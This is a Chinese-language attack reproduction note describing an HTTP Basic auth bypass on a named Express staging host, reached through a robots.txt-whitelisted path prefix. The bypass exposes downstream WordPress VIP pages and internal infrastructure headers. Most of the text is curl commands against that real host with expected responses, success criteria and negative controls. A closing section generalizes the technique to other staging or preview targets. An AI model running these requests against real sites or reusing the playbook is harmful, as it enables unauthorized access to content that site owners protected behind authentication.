# Express Basic 门 + robots.txt 白名单前缀剥离反代 → 匿名拿下游 WordPress VIP 页面与内部头

## 目标形态
- 前置：Cloudflare
- 应用层：Express（x-powered-by: Express），HTTP Basic 门，realm 写在 401 里（本例 realm="newsgroup"）
- robots.txt：200、免鉴权、显式 Allow 某个业务前缀
- 下游：WordPress VIP 源站（x-powered-by: WordPress VIP）

## 复现命令（只读、单线程、间隔 ≥2.7s）

```bash
H=rjs-staging.money.com
ID=4518913

# 1) 基线：默认路由被 Basic 保护
curl -sSk -i "https://$H/" | head -15
#   期望 HTTP/2 401 + www-authenticate: Basic realm="newsgroup" + content-length: 64

# 2) 门外情报：robots.txt 泄露白名单前缀
curl -sSk "https://$H/robots.txt"
#   期望 200/106B:
#   User-agent: *
#   Allow: /money/4518913/vice-presidential-debate-national-debt/
#   Allow: /distrjs/*
#   Disallow: /

# 3) 核心：白名单前缀根，绕过 Basic 门
curl -sSk -i "https://$H/money/$ID/"
#   期望：无 www-authenticate；HTTP/2 410；content-type: text/html; charset=UTF-8
#         x-powered-by: WordPress VIP <https://wpvip.com>
#         host-header: <32 hex>
#         x-rq: <edge> <n> <n> <n>
#         x-hacker: If you're reading this, ...
#         link: <https://money.com/wp-json/>; rel="https://api.w.org/"
#         body 为完整 WP 页：<title>Page not found | MONEY: Personal Finance News &amp; Advice</title>

# 4) 机制证据：前缀在鉴权中间件之前被剥离
curl -sSk -i "https://$H/money/$ID/wp-login.php"
#   期望 HTTP/2 302 + location: /wp-login.php + x-powered-by: Express
curl -sSk -i "https://$H/money/$ID/wp-json/"
#   期望 301 + location: /wp-json/

# 5) 阴性对照：非白名单前缀仍然 401
for p in /admin/ /api/; do
  curl -sSk -o /dev/null -w "$p %{http_code} %{size_download}\n" "https://$H$p"
done
#   期望 /admin/ 401 64  /api/ 401 64
```

## 判据
成立 = 步骤 3 同时满足：
1. 无 `www-authenticate`
2. 返回的是下游源站语义（本例 410 或 200 + 真实站点 title）
3. 带下游基础设施头（`x-powered-by: WordPress VIP` / `host-header` / `x-rq`）

不要用 content-length 判：实测同一路径 54134B 与 83370B 都出现过，差异来自压缩/渲染。

## 失败/否定信息
- 跟随 `/money/<ID>/wp-login.php` 的 302 → 落回根路由 → 401，拿不到后台壳。
- `/money/<ID>/wp-json/` 仅 301，未拿到 JSON API 数据。
- 未取得任何 draft、草稿、用户数据；本条是 info-expose 级，不是后台入口。
- Cloudflare 偶发对 `/wp-login.php` 直接投 `cf-mitigated: challenge`（403），属边缘波动。

## 通用化
换目标时把 `$H` 换成 staging/preview 主机，`$ID` 取 robots.txt 的 Allow 前缀。
robots.txt 不存在时，退而看 `/.well-known/`、前端 bundle 里的代理前缀、401 页的 realm 线索。
